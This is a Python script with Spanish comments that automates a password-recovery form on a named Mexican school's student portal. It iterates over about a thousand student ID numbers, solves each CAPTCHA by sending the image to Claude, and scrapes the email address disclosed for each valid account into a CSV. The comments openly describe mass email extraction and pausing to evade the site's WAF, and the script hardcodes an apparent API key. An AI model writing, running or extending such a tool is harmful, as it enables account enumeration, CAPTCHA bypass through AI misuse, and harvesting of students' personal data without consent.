import requests
import time
import re
import base64
import csv
import anthropic
from anthropic.types import TextBlock
from bs4 import BeautifulSoup, Tag
from typing import Literal
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIGURACIÓN =================
ANTHROPIC_API_KEY = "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"
URL = "https://www.saes.cecyt9.ipn.mx/SendEmail/RecuperaPass.aspx"

START_BOLETA = 2025090001
END_BOLETA = 2025090999
# =================================================

client = anthropic.Anthropic(api_key=ANTHROPIC_API_KEY)

MediaType = Literal["image/jpeg", "image/png", "image/gif", "image/webp"]


def detect_media_type(data: bytes) -> MediaType:
    if data.startswith(b"\xff\xd8\xff"):
        return "image/jpeg"
    if data.startswith(b"\x89PNG\r\n\x1a\n"):
        return "image/png"
    if data.startswith(b"GIF87a") or data.startswith(b"GIF89a"):
        return "image/gif"
    if data.startswith(b"RIFF") and data[8:12] == b"WEBP":
        return "image/webp"
    return "image/jpeg"


def get_captcha_claude(session, soup):
    vcid_input = soup.find(
        "input",
        {"id": "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha"},
    )
    if not isinstance(vcid_input, Tag):
        return None, None
    vcid = vcid_input.get("value")
    if not vcid:
        return None, None

    img_url = f"https://www.saes.cecyt9.ipn.mx/BotDetectCaptcha.ashx?get=image&c=c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha&t={vcid}"
    img_res = session.get(img_url)
    media_type = detect_media_type(img_res.content)
    img_base64 = base64.b64encode(img_res.content).decode("utf-8")

    prompt = "Extract exactly the 3 or 4 alphanumeric characters from this CAPTCHA image. Return ONLY the characters, no extra text."
    try:
        response = client.messages.create(
            model="claude-sonnet-4-6",
            max_tokens=10,
            messages=[
                {
                    "role": "user",
                    "content": [
                        {
                            "type": "image",
                            "source": {
                                "type": "base64",
                                "media_type": media_type,
                                "data": img_base64,
                            },
                        },
                        {"type": "text", "text": prompt},
                    ],
                }
            ],
        )
        text_block = next(
            (block for block in response.content if isinstance(block, TextBlock)), None
        )
        if not text_block:
            return vcid, None
        captcha_text = re.sub(r"[^a-zA-Z0-9]", "", text_block.text.strip())
        return (vcid, captcha_text) if len(captcha_text) >= 3 else (vcid, None)
    except Exception:
        return vcid, None


def check_boleta(session, boleta):
    """Devuelve el correo si la boleta existe, None si no."""
    while True:  # Bucle para reintentar si el captcha falla
        try:
            res = session.get(URL, verify=False, timeout=10)
            soup = BeautifulSoup(res.text, "html.parser")

            vs_input = soup.find("input", {"id": "__VIEWSTATE"})
            ev_input = soup.find("input", {"id": "__EVENTVALIDATION"})
            if not isinstance(vs_input, Tag) or not isinstance(ev_input, Tag):
                return None

            vcid, captcha_text = get_captcha_claude(session, soup)
            if not captcha_text:
                continue  # Reintenta con otro captcha

            data = {
                "__EVENTTARGET": "",
                "__EVENTARGUMENT": "",
                "__VIEWSTATE": vs_input.get("value"),
                "__VIEWSTATEGENERATOR": "B6DB4BEE",
                "__EVENTVALIDATION": ev_input.get("value"),
                "ctl00$mainCopy$Txt_usuario": str(boleta),
                "ctl00$mainCopy$CaptchaCodeTextBox_Recupera": captcha_text,
                "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": vcid,
                "LBD_BackWorkaround_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": "0",
                "ctl00$mainCopy$sndmail": "Enviar Correo",
            }

            res = session.post(URL, data=data, verify=False, timeout=15)

            if "Captcha incorrecto" in res.text:
                continue  # Reintenta con otro captcha

            # Buscar el correo en la respuesta
            match = re.search(
                r"Correo enviado correctamente a:\s*(.*?)</font>",
                res.text,
                re.IGNORECASE,
            )
            if match:
                email = match.group(1).strip()
                if "@" in email:  # Asegurarnos de que sea un correo real
                    return email

            # Si el captcha fue correcto pero no hay correo, la boleta no existe
            return None

        except requests.exceptions.RequestException:
            time.sleep(3)
            continue


def main():
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})

    print(f"[*] Iniciando extracción masiva de correos.")
    print(f"[*] Rango: {START_BOLETA} hasta {END_BOLETA}")
    print("[*] Los resultados se guardarán en 'correos_extraidos.csv'\n")

    # Abrir archivo CSV para ir guardando en tiempo real
    with open("correos_extraidos.csv", mode="w", newline="", encoding="utf-8") as file:
        writer = csv.writer(file)
        writer.writerow(["Boleta", "Correo"])  # Cabecera del CSV

        for boleta in range(START_BOLETA, END_BOLETA + 1):
            print(f"[?] Probando boleta: {boleta}...", end=" ")

            email = check_boleta(session, boleta)

            if email:
                print(f"¡ENCONTRADO! -> {email}")
                writer.writerow([boleta, email])
                file.flush()  # Forzar escritura en disco por si se corta el script
            else:
                print("No existe.")

            # Pausa de 1.5 segundos para evadir el WAF y no saturar a Claude
            time.sleep(1.5)

    print("\n[+] Extracción finalizada. Revisa 'correos_extraidos.csv'.")


if __name__ == "__main__":
    main()
